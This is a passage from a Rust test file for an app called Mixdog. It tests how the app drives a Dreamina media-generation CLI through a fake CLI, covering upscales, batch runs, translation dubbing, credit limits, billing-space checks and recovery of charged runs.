    assert!(!inner.calls().iter().any(|call| call.starts_with(&["model".to_owned(), "upscale".to_owned()]) && call.contains(&"image".to_owned())));
    let refusal = edit_image(&dreamina, EDIT_UPSCALE, json!({ "resolution": "4K", "detail": 70 }), "an orange cat").await.unwrap_err();
    assert_eq!(refusal.message, "The installed Dreamina CLI takes no detail for this rework.");
    assert!(!inner.steps().iter().any(|step| step == "node upscale"));

    let dir = tempfile::tempdir().unwrap();
    let unknown =
        Arc::new(StatedSchema { inner: FakeCli::new(8), schema: json!({ "subcommands": [{ "name": "model", "subcommands": [{ "name": "catalog" }] }] }) });
    let dreamina = stationary(unknown, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let failure = dreamina.models().await.unwrap_err();
    assert_eq!(failure.message.as_deref(), Some("The installed Dreamina CLI has no `model ls` or `model list` that Mixdog can read; update Mixdog."));
}

/// Only an image upscale takes a plain mode and a detail strength: a video upscale asked for either is refused with
/// the reason before its clip is uploaded, instead of running without what was asked.
#[tokio::test]
async fn a_video_upscale_refuses_what_only_an_image_upscale_takes() {
    let (_dir, cli, dreamina) = connected(8).await;
    dreamina.models().await.unwrap();
    let source = [clip("video", "video/mp4", None)];
    for (options, message) in
        [(json!({ "resolution": "4K", "detail": 70 }), "A video upscale takes no detail."), (json!({ "mode": "normal" }), "A video upscale takes no mode.")]
    {
        let refusal = generate(&dreamina, ("video", EDIT_UPSCALE), options, Vec::new(), &source).await.unwrap_err();
        assert_eq!((refusal.message.as_str(), refusal.code.as_deref()), (message, Some("MEDIA_OPTION_UNSUPPORTED")));
    }
    assert!(!cli.steps().iter().any(|step| step == "resource upload" || step == "node upscale"), "{:?}", cli.steps());
}

/// From CLI 1.5 Seed Audio 1.5 dubs a video in a voice from its list: a voice that is optional for a mode keeps that
/// mode in reach, while words alone still read in the voice.
#[tokio::test]
async fn a_voice_optional_for_dubbing_dubs_a_video_in_it() {
    let row = grouped_speech_row();
    let dubbed = mode_for(&row, Counts { video: 1, ..Counts::default() }, None, true).expect("dubbing takes a video and a voice");
    assert_eq!(dubbed["scenario"], "omni-dubbing");
    assert_eq!(mode_for(&row, Counts::default(), None, true).unwrap()["scenario"], "text-reading");

    let (_dir, cli, dreamina) = connected_newer(6).await;
    let video = [clip("video", "video/mp4", None)];
    generate(&dreamina, ("audio", "seed_audio_v1_5"), json!({ "voice": "1921" }), Vec::new(), &video).await.unwrap();
    let create = cli.call_of("node create");
    assert!(create.contains(&"--scenario=omni-dubbing".to_owned()) && create.contains(&"--voice-id=1921".to_owned()), "{create:?}");
}

/// A CLI whose post-edit specification fails while `failing` is set.
struct SpecFailCli {
    inner: Arc<FakeCli>,
    failing: AtomicBool,
}

#[async_trait]
impl DreaminaCli for SpecFailCli {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if self.failing.load(Ordering::SeqCst) && args.iter().any(|arg| arg == "post_edit") {
            self.inner.calls.lock().unwrap().push(args);
            return CliReply { exit: 1, timed_out: true, body: json!({ "ok": false, "error": { "message": "spec service failed" } }), output: String::new() };
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// An upscale specification that fails to answer leaves the catalog incomplete, with a warning, and the next read
/// asks again and offers the upscale models it names.
#[tokio::test]
async fn an_upscale_specification_that_failed_is_asked_again() {
    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(SpecFailCli { inner: FakeCli::new(8), failing: AtomicBool::new(true) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set_catalog_retry_cooldown(Duration::from_millis(20));
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let named = |rows: &[Value]| edit_offers("image", &project(rows).image[0].controls)[0].get("upscaleModel").cloned();
    let (rows, warning) = dreamina.models_with_warning().await.unwrap();
    assert!(warning.is_some(), "a specification that failed is not a complete catalog");
    assert_eq!(named(&rows), None);

    cli.failing.store(false, Ordering::SeqCst);
    let deadline = tokio::time::Instant::now() + mixdog_testkit::HANG_LIMIT;
    loop {
        let (rows, warning) = dreamina.models_with_warning().await.unwrap();
        if warning.is_none() && named(&rows) == Some(json!(["image_upscale_paz"])) {
            break;
        }
        assert!(tokio::time::Instant::now() < deadline, "the specification was not asked again");
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
}

/// The node ids `cli` saved sources under, in order.
fn imported_nodes(cli: &FakeCli) -> Vec<String> {
    cli.calls().iter().filter(|call| call.starts_with(&["node".to_owned(), "create".to_owned()])).map(|call| value_of(call, "--node-id").to_owned()).collect()
}

/// Every call that ran `step` (its first words).
fn runs_of(cli: &FakeCli, step: &[&str]) -> Vec<Vec<String>> {
    cli.calls().into_iter().filter(|call| call.len() >= step.len() && call.iter().zip(step).all(|(word, wanted)| word == wanted)).collect()
}

/// The bytes a result was downloaded with past the fake's own: the resource it came from.
fn made_from(cli: &FakeCli, media: &GeneratedMedia) -> Vec<String> {
    media.outputs.iter().map(|output| String::from_utf8_lossy(&output.bytes[cli.result.len()..]).into_owned()).collect()
}

/// Several sources are one batch: each saved as its own node, all submitted in one call with a submit id each and the
/// credit limit as the ceiling of the whole batch; the results come back in the order of their sources, one that
/// made nothing is named beside the rest, a batch above the limit runs nothing, and more sources than the CLI takes
/// at once upload nothing.
#[tokio::test]
async fn a_batch_reworks_every_source_under_one_ceiling_and_maps_results_back_in_order() {
    let (_dir, cli, dreamina) = connected(8).await;
    let pictures = vec![finished_image().await, finished_image().await, finished_image().await];
    let media = generate(&dreamina, ("image", EDIT_UPSCALE), json!({ "resolution": "4K" }), pictures, &[]).await.unwrap();
    let imported = imported_nodes(&cli);
    let upscales = runs_of(&cli, &["node", "upscale", "image"]);
    assert_eq!(upscales.len(), 1, "one submission for the whole batch");
    assert_eq!(values_of(&upscales[0], "--node-id"), imported);
    assert_eq!(values_of(&upscales[0], "--submit-id").len(), 3);
    assert_eq!(value_of(&upscales[0], "--credit-ceiling"), "100");
    assert_eq!(made_from(&cli, &media), imported.iter().map(|node| format!("made-{node}")).collect::<Vec<_>>(), "each result is its own source's");
    let order: Vec<Value> = media.outputs.iter().map(|output| output.meta["sourceIndex"].clone()).collect();
    assert_eq!(order, [json!(0), json!(1), json!(2)]);
    assert_eq!(media.credits, Some(24));
    assert!(media.outputs[0].meta.get("warning").is_none());
    assert!(dreamina.pending_submissions().await.is_empty());

    cli.failing.lock().unwrap().push("1".to_owned());
    let clips = [clip("video", "video/mp4", None), clip("video", "video/mp4", None), clip("video", "video/mp4", None)];
    let media = generate(&dreamina, ("video", EDIT_INTERPOLATE), json!({ "fps": 60 }), Vec::new(), &clips).await.unwrap();
    let order: Vec<Value> = media.outputs.iter().map(|output| output.meta["sourceIndex"].clone()).collect();
    assert_eq!(order, [json!(0), json!(2)], "what was made, in the order of its sources");
    let warning = media.outputs[0].meta["warning"].as_str().unwrap_or_default();
    assert!(warning.contains("made 2 of 3") && warning.contains("source 2"), "{warning}");
    assert_eq!(media.credits, Some(16));
    assert!(runs_of(&cli, &["node", "interpolate", "video"])[0].contains(&"--fps=60".to_owned()));

    dreamina.set(&json!({ "creditLimit": 10 })).await.unwrap();
    let waits = runs_of(&cli, &["operation", "wait"]).len();
    let two = [clip("video", "video/mp4", None), clip("video", "video/mp4", None)];
    let refused = generate(&dreamina, ("video", EDIT_INTERPOLATE), json!({ "fps": 60 }), Vec::new(), &two).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"), "{}", refused.message);
    assert!(refused.message.contains("16 credits"), "{}", refused.message);
    assert_eq!(runs_of(&cli, &["operation", "wait"]).len(), waits, "nothing of the batch ran");
    let sources = values_of(runs_of(&cli, &["node", "interpolate", "video"]).last().unwrap(), "--node-id");
    let deleted = deleted_nodes(&cli);
    assert!(sources.iter().all(|node| deleted.contains(node)), "the refused batch leaves no source behind");

    let uploads = runs_of(&cli, &["resource", "upload"]).len();
    let mut many = Vec::new();
    for _ in 0..21 {
        many.push(finished_image().await);
    }
    let refused = generate(&dreamina, ("image", EDIT_CUTOUT), json!({}), many, &[]).await.unwrap_err();
    assert_eq!(refused.message, "This rework takes at most 20 images at once; 21 were given.");
    assert_eq!(runs_of(&cli, &["resource", "upload"]).len(), uploads);
}

/// Every run of a batch is followed on its own: one Dreamina holds no record of now leaves the others' results handed
/// back and stays journaled by its id once they are saved, and after a restart only it is collected, without the
/// batch being submitted again or a saved result taking its place.
#[tokio::test]
async fn a_batch_run_not_followed_now_is_collected_after_a_restart_beside_the_others() {
    let (dir, cli, dreamina) = connected(8).await;
    cli.unknown.lock().unwrap().push("1".to_owned());
    let mut options = json!({ "fps": 60 });
    options[JOB_ID_OPTION] = json!("job-batch-open");
    let clips = [clip("video", "video/mp4", None), clip("video", "video/mp4", None), clip("video", "video/mp4", None)];
    let media = generate(&dreamina, ("video", EDIT_INTERPOLATE), options.clone(), Vec::new(), &clips).await.unwrap();
    let placed = |media: &GeneratedMedia, key: &str| media.outputs.iter().map(|output| output.meta[key].clone()).collect::<Vec<_>>();
    assert_eq!(placed(&media, "sourceIndex"), [json!(0), json!(2)], "the third is followed although the second was not");
    assert_eq!(placed(&media, "outputIndex"), [json!(0), json!(2)]);
    assert!(media.outputs[0].meta["warning"].as_str().is_some_and(|warning| warning.contains("source 2")), "{:?}", media.outputs[0].meta);
    let submitted = values_of(&runs_of(&cli, &["node", "interpolate", "video"])[0], "--submit-id");

    assert!(!super::dreamina::finalize_saved("job-batch-open").await, "a run is still open");
    let journaled = dreamina.pending_submissions().await.remove("job-batch-open").expect("the open run stays journaled");
    let collected: Vec<bool> = journaled.items.iter().map(|item| item.collected).collect();
    assert_eq!(collected, [true, false, true]);
    assert!(!deleted_nodes(&cli).contains(&"node_output_1".to_owned()), "the open run's result stays on the canvas");

    let restarted_cli = FakeCli::new(8);
    let restarted = stationary(restarted_cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    options[RESUME_OPTION] = serde_json::to_value(&journaled).unwrap();
    let media = generate(&restarted, ("video", EDIT_INTERPOLATE), options, Vec::new(), &[]).await.unwrap();
    assert_eq!((placed(&media, "sourceIndex"), placed(&media, "outputIndex")), (vec![json!(1)], vec![json!(1)]));
    assert!(runs_of(&restarted_cli, &["node", "interpolate"]).is_empty(), "the batch is not submitted again");
    let waited: Vec<String> = runs_of(&restarted_cli, &["operation", "wait"]).into_iter().map(|call| call[2].clone()).collect();
    assert_eq!(waited, [submitted[1].clone()]);
    assert!(super::dreamina::finalize_saved("job-batch-open").await);
    assert!(restarted.pending_submissions().await.is_empty());
}

/// A video edit saves its one video as a node, uploads the pictures it names, and runs the prompt on it with them
/// under the credit limit; two videos, or no prompt, run nothing.
#[tokio::test]
async fn a_video_edit_runs_its_prompt_on_the_video_with_the_pictures_it_names() {
    let (_dir, cli, dreamina) = connected_newer(9).await;
    let edit = |prompt: &'static str, clips: Vec<MediaClip>, pictures: Vec<ImageReference>| {
        let dreamina = dreamina.clone();
        async move {
            let (cancel, options) = (CancellationToken::new(), json!({}));
            dreamina
                .generate(DreaminaRequest {
                    kind: "video",
                    model: EDIT_VIDEO_EDIT,
                    prompt,
                    options: &options,
                    references: pictures,
                    clips,
                    cancel: &cancel,
                    progress: &|_| {},
                })
                .await
        }
    };
    let source = clip("video", "video/mp4", Some(json!({ "durationSeconds": 5.0 })));
    let media = edit("Make it rain", vec![source.clone()], vec![finished_image().await]).await.unwrap();
    assert_eq!((media.outputs.len(), media.credits, media.outputs[0].duration_seconds), (1, Some(9), Some(5.0)));
    let import = cli.call_of("node create");
    assert_eq!(import[2], "video");
    let run = cli.call_of("node video-edit");
    assert_eq!(value_of(&run, "--node-id"), value_of(&import, "--node-id"));
    assert_eq!(value_of(&run, "--prompt"), "Make it rain");
    assert_eq!(values_of(&run, "--ref"), ["res:upload-1"]);
    assert_eq!(value_of(&run, "--credit-ceiling"), "100");
    let uploaded: Vec<String> = runs_of(&cli, &["resource", "upload"]).iter().map(|call| value_of(call, "--type").to_owned()).collect();
    assert_eq!(uploaded, ["video", "image"]);
    assert_eq!(deleted_nodes(&cli), [value_of(&import, "--node-id").to_owned(), "node_output".to_owned()]);

    let two = edit("Make it rain", vec![source.clone(), source.clone()], Vec::new()).await.unwrap_err();
    assert_eq!(two.code.as_deref(), Some("MEDIA_TOO_MANY_REFERENCES"));
    let unsaid = edit(" ", vec![source], Vec::new()).await.unwrap_err();
    assert_eq!(unsaid.code.as_deref(), Some("MEDIA_OPTION_UNSUPPORTED"));
    assert_eq!(runs_of(&cli, &["node", "video-edit"]).len(), 1);
}

/// A translation's languages are read without charge from the video; it then dubs the video into each asked
/// language as Dreamina spells it, in one batch, each result with its language and subtitle in the order asked; a
/// language that made nothing is named beside the rest, and one not offered or asked twice submits nothing.
#[tokio::test]
async fn a_translation_reads_its_languages_free_and_dubs_each_with_its_subtitle() {
    let (_dir, cli, dreamina) = connected_newer(7).await;
    let submitted = |cli: &FakeCli| runs_of(cli, &["node", "translate", "video"]).into_iter().filter(|call| call[3] != "inspect").collect::<Vec<_>>();
    let source = [clip("video", "video/mp4", None)];
    let offered = dreamina.translation_languages(&source[0]).await.unwrap();
    assert_eq!((offered["languages"].clone(), offered["maxLanguages"].clone()), (json!(["en", "ja", "ko"]), json!(20)));
    assert_eq!(offered["maxSourceSeconds"].as_f64(), Some(360.0));
    assert!(submitted(&cli).is_empty());
    assert_eq!(deleted_nodes(&cli), imported_nodes(&cli), "the video saved for the question is taken off");

    let media =
        generate(&dreamina, ("video", EDIT_TRANSLATE), json!({ "targetLanguages": ["ja", "EN"], "subtitles": true }), Vec::new(), &source).await.unwrap();
    let run = &submitted(&cli)[0];
    let steps = cli.calls();
    let at = |wanted: &Vec<String>| steps.iter().rposition(|call| call == wanted).unwrap();
    assert!(at(&runs_of(&cli, &["node", "translate", "video", "inspect"]).last().unwrap().clone()) < at(run), "checked before it is submitted");
    assert_eq!(values_of(run, "--target-language"), ["ja", "en"]);
    assert_eq!(values_of(run, "--submit-id").len(), 2);
    assert_eq!(value_of(run, "--credit-ceiling"), "100");
    assert_eq!(made_from(&cli, &media), ["made-ja", "made-en"]);
    let languages: Vec<Value> = media.outputs.iter().map(|output| output.meta["language"].clone()).collect();
    assert_eq!(languages, [json!("ja"), json!("en")]);
    let sources: Vec<Value> = media.outputs.iter().map(|output| output.meta["sourceIndex"].clone()).collect();
    assert_eq!(sources, [json!(0), json!(0)], "both dub the one source video");
    assert!(media.outputs[1].meta["subtitle"]["text"].as_str().is_some_and(|text| text.contains("made-en")), "{:?}", media.outputs[1].meta);
    assert_eq!(media.credits, Some(14));

    cli.failing.lock().unwrap().push("en".to_owned());
    let media = generate(&dreamina, ("video", EDIT_TRANSLATE), json!({ "targetLanguages": ["ja", "en"] }), Vec::new(), &source).await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.outputs[0].meta["language"], "ja");
    assert!(media.outputs[0].meta["warning"].as_str().is_some_and(|warning| warning.contains("en (")), "{:?}", media.outputs[0].meta);

    let before = submitted(&cli).len();
    let unknown = generate(&dreamina, ("video", EDIT_TRANSLATE), json!({ "targetLanguages": ["xx"] }), Vec::new(), &source).await.unwrap_err();
    assert_eq!(unknown.message, "xx is not offered. This video translates into en, ja, ko (up to 20 at once); name them in targetLanguages.");
    let uploads = runs_of(&cli, &["resource", "upload"]).len();
    let twice = generate(&dreamina, ("video", EDIT_TRANSLATE), json!({ "targetLanguages": ["en", "EN"] }), Vec::new(), &source).await.unwrap_err();
    assert_eq!(twice.message, "EN is asked for twice.");
    assert_eq!(runs_of(&cli, &["resource", "upload"]).len(), uploads, "a malformed list uploads nothing");
    assert_eq!(submitted(&cli).len(), before);
}

/// The selected space is what pays: its credits are the ones shown (a team member's allocation in a team space), the
/// teams the account can use and a CLI too old for them are surfaced, and choosing a space moves runs onto a canvas
/// of that space. A CLI without spaces shows the personal account.
#[tokio::test]
async fn the_space_that_pays_is_shown_with_its_credits_and_can_be_chosen() {
    let (_dir, cli, dreamina) = connected_newer(6).await;
    let status = dreamina.status().await;
    assert_eq!(status["space"], json!({ "kind": "personal" }));
    assert_eq!(status["account"]["credits"], "45194", "the selected space's balance");

    *cli.discovery.lock().unwrap() = Some(json!({ "status": "known", "hasTeamSpace": true,
        "teams": [{ "teamId": "123", "name": "Studio Team", "role": "member", "status": "active" }],
        "clientUpgrade": { "currentVersion": "1.5.2", "minimumSupportedVersion": "1.6.0", "upgradeUrl": "https://dreamina.example/cli" } }));
    let status = dreamina.status().await;
    assert_eq!(status["teams"]["teams"][0]["teamId"], "123");
    assert_eq!((status["update"]["version"].clone(), status["update"]["required"].clone()), (json!("1.6.0"), json!(true)));

    generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap();
    let status = dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap();
    assert!(runs_of(&cli, &["space", "use", "team", "123"]).len() == 1);
    assert_eq!(status["space"], json!({ "kind": "team", "teamId": "123", "teamName": "Studio Team", "role": "member" }));
    assert_eq!(status["account"]["credits"], "800", "a team space bills this member's allocation");
    generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap();
    assert_eq!(runs_of(&cli, &["canvas", "create"]).len(), 2, "runs move onto a canvas of the chosen space");

    assert!(dreamina.set(&json!({ "space": { "team": "abc" } })).await.is_err());
    assert_eq!(runs_of(&cli, &["space", "use"]).len(), 1, "a malformed team id switches nothing");
    let status = dreamina.set(&json!({ "space": "personal" })).await.unwrap();
    assert_eq!(status["space"]["kind"], "personal");

    let (_old_dir, _old_cli, old) = connected(6).await;
    let status = old.status().await;
    assert_eq!(
        (status["space"].clone(), status["account"]["credits"].clone(), status["accountError"].clone()),
        (json!({ "kind": "personal" }), json!("59026"), Value::Null)
    );
}

/// A run is checked against the space chosen in Mixdog, the personal one until a team is chosen there, from the
/// first run of a start: switched to a team outside Mixdog, every run is refused before any canvas or node is made,
/// naming who would pay and the ways back, and a status read shows the mismatch without adopting it. Choosing the
/// team in Mixdog lets runs go.
#[tokio::test]
async fn a_run_the_space_chosen_in_mixdog_would_not_pay_for_is_refused_whatever_a_status_read_saw() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    cli.newer.store(true, Ordering::SeqCst);
    let media = dir.path().join("media");
    std::fs::create_dir_all(&media).unwrap();
    std::fs::write(media.join("dreamina.json"), json!({ "connected": true, "accountKey": "userId:1" }).to_string()).unwrap();
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    let first = stationary(cli.clone(), dir.path(), io);
    generate_image(&first, options.clone()).await.expect("the personal space pays before any status is read");

    cli.team.store(true, Ordering::SeqCst);
    let placed = || runs_of(&cli, &["canvas"]).len() + runs_of(&cli, &["node"]).len() + runs_of(&cli, &["resource"]).len();
    let before = placed();
    let status = first.status().await;
    assert_eq!((status["space"]["kind"].clone(), status["chosenSpace"].clone()), (json!("team"), json!({ "kind": "personal" })));
    assert!(status["spaceMismatch"].as_str().is_some_and(|mismatch| mismatch.contains("the team space Studio Team (123)")), "{status}");
    let refused = generate_image(&first, options.clone()).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_PAYER_CHANGED"));
    for named in ["the team space Studio Team (123)", "your personal space", "dreamina-canvas space use personal"] {
        assert!(refused.message.contains(named), "{named} in {}", refused.message);
    }
    let restarted = stationary(cli.clone(), dir.path(), io);
    let refused = generate_image(&restarted, options.clone()).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "a start's first run is checked the same");
    assert_eq!(placed(), before, "a refused run places nothing");

    let status = restarted.set(&json!({ "space": { "team": "123" } })).await.unwrap();
    assert_eq!((status["chosenSpace"]["teamId"].clone(), status["spaceMismatch"].clone()), (json!("123"), Value::Null));
    generate_image(&restarted, options).await.unwrap();
}

/// A charged run Dreamina never resolves keeps the space until the user stops its recovery, the only thing that lets
/// it go: status lists it with where its result is, a stop without the user's word changes nothing, and a confirmed
/// one deletes nothing on Dreamina, submits nothing again and says where the result stays. A journal that cannot be
/// read keeps the space too.
#[tokio::test]
async fn stopping_the_recovery_of_a_run_dreamina_never_resolves_is_what_releases_the_space() {
    let (dir, cli, dreamina) = connected_newer(6).await;
    let journal = dir.path().join("media");
    let stuck = json!({ "kind": "rework", "submitId": "submit-stuck", "projectId": "project-1", "nodeId": "node_source",
        "outputNodeId": "node_stuck", "canvasUrl": "https://dreamina.example/canvas" });
    super::dreamina::mutate_submissions(&journal, |map| {
        map.insert("job-stuck".into(), stuck);
        true
    })
    .unwrap();
    let names_where = |text: &str| text.contains("node_stuck") && text.contains("https://dreamina.example/canvas");

    let status = dreamina.status().await;
    assert_eq!(status["recovering"][0]["job"], "job-stuck", "{status}");
    assert!(status["recovering"][0]["location"].as_str().is_some_and(names_where), "{status}");
    let held = dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap_err();
    assert!(held.contains("charged run") && held.contains("job-stuck"), "{held}");

    let unconfirmed = dreamina.set(&json!({ "stopRecovery": { "job": "job-stuck" } })).await.unwrap_err();
    assert!(names_where(&unconfirmed), "{unconfirmed}");
    assert!(read_submissions(&journal).contains_key("job-stuck"), "nothing stops without the user's word");

    let calls = cli.calls().len();
    let stopped = dreamina.set(&json!({ "stopRecovery": { "job": "job-stuck", "confirmed": true } })).await.unwrap();
    assert_eq!(stopped["stoppedRecovery"]["job"], "job-stuck");
    assert!(stopped["stoppedRecovery"]["location"].as_str().is_some_and(names_where), "{stopped}");
    assert_eq!(stopped["recovering"], json!([]));
    assert!(read_submissions(&journal).is_empty());
    let since = cli.steps().split_off(calls);
    assert!(since.iter().all(|step| !step.starts_with("node") && !step.starts_with("operation")), "nothing deleted or run again: {since:?}");
    dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap();

    let runs_file = journal.join("dreamina-runs.json");
    std::fs::remove_file(&runs_file).unwrap();
    std::fs::create_dir(&runs_file).unwrap();
    let unreadable = dreamina.set(&json!({ "space": "personal" })).await.unwrap_err();
    assert!(unreadable.contains("could not be read"), "{unreadable}");
    assert!(runs_of(&cli, &["space", "use", "personal"]).is_empty());
}

/// A run is charged only to the account and the space chosen in Mixdog. A canvas Dreamina makes while its space is
/// switched outside Mixdog, even switched back at once, is never kept or placed on; another account signed in to the
/// CLI pays for nothing, its personal space no more than a team, until it is connected in Mixdog.
#[tokio::test]
async fn a_run_is_charged_only_to_the_account_and_space_chosen_in_mixdog_or_refused() {
    let (_dir, cli, dreamina) = connected_newer(6).await;
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    let placed = || runs_of(&cli, &["node"]).len() + runs_of(&cli, &["resource"]).len();
    for stays_switched in [false, true] {
        *cli.made_elsewhere.lock().unwrap() = Some(stays_switched);
        let refused = generate_image(&dreamina, options.clone()).await.unwrap_err();
        assert_eq!(refused.code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "{}", refused.message);
        cli.team.store(false, Ordering::SeqCst);
    }
    assert_eq!(placed(), 0, "nothing is placed on a canvas another space pays for");
    generate_image(&dreamina, options.clone()).await.unwrap();
    assert!(cli.calls().iter().all(|call| value_of(call, "--project-id") != "project-elsewhere"), "{:?}", cli.calls());

    cli.user.store(2, Ordering::SeqCst);
    let before = placed();
    let status = dreamina.status().await;
    assert!(status["spaceMismatch"].as_str().is_some_and(|mismatch| mismatch.contains("another account")), "{status}");
    let refused = generate_image(&dreamina, options.clone()).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_PAYER_CHANGED"));
    assert!(refused.message.contains("another account"), "{}", refused.message);
    assert_eq!(placed(), before, "another account's personal space pays for nothing");
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    generate_image(&dreamina, options).await.unwrap();
}

/// A price check and a translation check put the user's content only on a canvas of the account and space chosen in
/// Mixdog: with another space or account selected outside Mixdog, both are refused before a canvas is made or
/// anything is uploaded.
#[tokio::test]
async fn a_price_or_translation_check_places_nothing_where_mixdog_was_not_told_to_pay() {
    let (_dir, cli, dreamina) = connected_newer(7).await;
    let video = clip("video", "video/mp4", None);
    cli.team.store(true, Ordering::SeqCst);
    let price = dreamina.price(("image", "seedream_4.5", ""), &json!({ "aspectRatio": "1:1", "resolution": "2K" }), Vec::new(), &[]).await.unwrap_err();
    assert_eq!(price.code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "{}", price.message);
    let team = dreamina.translation_languages(&video).await.unwrap_err();
    assert_eq!(team.code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "{}", team.message);
    cli.team.store(false, Ordering::SeqCst);
    cli.user.store(2, Ordering::SeqCst);
    let account = dreamina.translation_languages(&video).await.unwrap_err();
    assert_eq!(account.code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "{}", account.message);
    for step in ["canvas", "resource", "node"] {
        assert!(runs_of(&cli, &[step]).is_empty(), "{step}: {:?}", cli.steps());
    }
    cli.user.store(1, Ordering::SeqCst);
    assert!(dreamina.translation_languages(&video).await.unwrap()["languages"].is_array());
}

/// A journal of charged runs that cannot be read, or a run's record in it that cannot, is a recovery error that holds
/// what the run held, never a run that was not charged: status says so, the space stays, a damaged journal is kept as
/// it is and no run is charged without its record, and a job whose run cannot be read stays for the next start. A run
/// whose record cannot be read can still be let go.
#[tokio::test]
async fn an_unreadable_journal_or_run_record_is_a_recovery_error_never_a_run_that_was_not_charged() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    inner.newer.store(true, Ordering::SeqCst);
    let waiting = Arc::new(tokio::sync::Notify::new());
    let dreamina = stationary(Arc::new(HeldOrLostWait { inner: inner.clone(), waiting: waiting.clone(), lose: false }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina.clone()), Some(4));
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    let started =
        jobs.start(&json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a held fox", "options": options })).await.unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    waiting.notified().await;
    jobs.cancel(&job_id).await;
    settle_job(&jobs, &job_id).await;
    let restart = || {
        let restarted = stationary(FakeCli::new(6), dir.path(), io);
        MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(restarted), Some(4))
    };

    let journal = dir.path().join("media");
    super::dreamina::mutate_submissions(&journal, |map| {
        map.get_mut(&job_id).and_then(Value::as_object_mut).is_some_and(|run| run.shift_remove("submitId").is_some())
    })
    .unwrap();
    for _ in 0..2 {
        let unread = settle_job(&restart(), &job_id).await;
        assert_eq!(unread["status"], "failed", "{unread}");
        assert!(unread["error"].as_str().is_some_and(|error| error.contains("could not be read")), "{unread}");
    }
    let status = dreamina.status().await;
    assert!(status["recoveryError"].as_str().is_some_and(|error| error.contains(&job_id)), "{status}");
    assert_eq!(status["recovering"][0]["job"], json!(job_id), "{status}");
    let held = dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap_err();
    assert!(held.contains(&job_id), "{held}");
    let stopped = dreamina.set(&json!({ "stopRecovery": { "job": job_id, "confirmed": true } })).await.unwrap();
    assert!(stopped["stoppedRecovery"]["location"].as_str().is_some_and(|location| location.contains("project-1")), "{stopped}");

    let runs_file = super::dreamina::submissions_path(&journal);
    for damaged in [runs_file.clone(), runs_file.with_extension("json.bak")] {
        std::fs::write(&damaged, b"{ not a journal").unwrap();
    }
    let status = dreamina.status().await;
    assert!(status["recoveryError"].as_str().is_some_and(|error| error.contains("could not be read")), "{status}");
    let held = dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap_err();
    assert!(held.contains("could not be read"), "{held}");
    assert!(runs_of(&inner, &["space", "use"]).is_empty());
    let unread = settle_job(&restart(), &job_id).await;
    assert!(unread["error"].as_str().is_some_and(|error| error.contains("could not be read")), "{unread}");
    let runs = runs_of(&inner, &["node", "run"]).len();
    let unjournaled = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap_err();
    assert_eq!(unjournaled.code.as_deref(), Some("MEDIA_STORAGE_ERROR"), "{}", unjournaled.message);
    assert_eq!(runs_of(&inner, &["node", "run"]).len(), runs, "no run is charged without its record");
    assert_eq!(std::fs::read(&runs_file).unwrap(), b"{ not a journal", "a damaged journal is kept as it is");
}

/// A CLI whose `operation wait` is held until the wait is cancelled, or fails at once while `lose` is set; `waiting` is
/// told of each.
struct HeldOrLostWait {
    inner: Arc<FakeCli>,
    waiting: Arc<tokio::sync::Notify>,
    lose: bool,
}

#[async_trait]
impl DreaminaCli for HeldOrLostWait {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
            self.inner.calls.lock().unwrap().push(args);
            self.waiting.notify_one();
            if !self.lose {
                match cancel {
                    Some(cancel) => cancel.cancelled().await,
                    None => std::future::pending().await,
                }
            }
            return CliReply {
                exit: 1,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 1, "message": "The canvas is not reachable." } }),
                output: String::new(),
            };
        }
        self.inner.run(args, timeout, cancel).await
    }
}

